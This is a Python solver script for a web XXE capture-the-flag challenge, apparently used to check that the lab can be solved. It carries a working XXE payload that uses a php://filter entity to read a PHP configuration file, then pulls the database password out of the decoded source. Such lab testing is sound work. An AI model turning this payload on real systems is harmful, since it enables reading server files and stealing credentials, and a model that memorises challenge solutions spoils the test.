#!/usr/bin/env python3
"""Independent player for the Web-only XXE credential-discovery Challenge."""
import base64
import ipaddress
import os
import re
import urllib.parse
import urllib.request

BASE = os.environ.get("TARGET_URL", "http://127.0.0.1").rstrip("/")
ipaddress.ip_address(urllib.parse.urlsplit(BASE).hostname or "")
EXPECTED_CREDENTIAL = os.environ["EXPECTED_WEB_CREDENTIAL"]


def get(path):
    request = urllib.request.Request(BASE + path)
    with urllib.request.urlopen(request, timeout=10) as response:
        return response.status, response.read().decode("utf-8", "replace")


def submit_xml(xml):
    encoded = base64.b64encode(xml.encode("utf-8")).decode("ascii")
    data = urllib.parse.urlencode({"data": encoded}).encode()
    request = urllib.request.Request(BASE + "/tracker_diRbPr00f314.php", data=data)
    with urllib.request.urlopen(request, timeout=12) as response:
        return response.status, response.read().decode("utf-8", "replace")


status, home = get("/")
assert status == 200 and "Bounty Hunters" in home
status, portal = get("/portal.php")
assert status == 200 and "Portal under development" in portal
status, form = get("/log_submit.php")
assert status == 200 and "Bounty Report System - Beta" in form
assert "bountylog.js" in form
status, javascript = get("/resources/bountylog.js")
assert status == 200 and "tracker_diRbPr00f314.php" in javascript
print("PASS: Web-only player discovers the report form and XML submission endpoint", flush=True)

normal_xml = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    "<bugreport><title>Web Challenge Test</title><cwe>CWE-611</cwe>"
    "<cvss>2</cvss><reward>100</reward></bugreport>"
)
status, normal = submit_xml(normal_xml)
assert status == 200 and "Web Challenge Test" in normal
assert "If DB were ready, would have added:" in normal
print("PASS: normal report submission reaches the real PHP SimpleXML parser", flush=True)

xxe_xml = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    '<!DOCTYPE bugreport [<!ENTITY cfg SYSTEM '
    '"php://filter/convert.base64-encode/resource=/var/www/localhost/htdocs/db.php">]>'
    "<bugreport><title>Configuration Review</title><cwe>CWE-611</cwe>"
    "<cvss>6.5</cvss><reward>&cfg;</reward></bugreport>"
)
status, response = submit_xml(xxe_xml)
assert status == 200, response[:600]
match = re.search(r"Reward:\s*([A-Za-z0-9+/=]+)", response)
assert match, "XXE response did not contain the PHP filter output"
source = base64.b64decode(match.group(1), validate=True).decode("utf-8", "replace")
credential_match = re.search(r'\$dbpassword\s*=\s*"([^"]+)"\s*;', source)
assert credential_match, "XXE response did not disclose the configured credential"
credential = credential_match.group(1)
assert credential == EXPECTED_CREDENTIAL, "Web Question answer differs from the real disclosed credential"
print("PASS: XXE discloses the exact PHP configuration credential used by the Web Question", flush=True)
print("PASS: Web-only Challenge ends at credential discovery; no SSH or Linux foothold is used", flush=True)
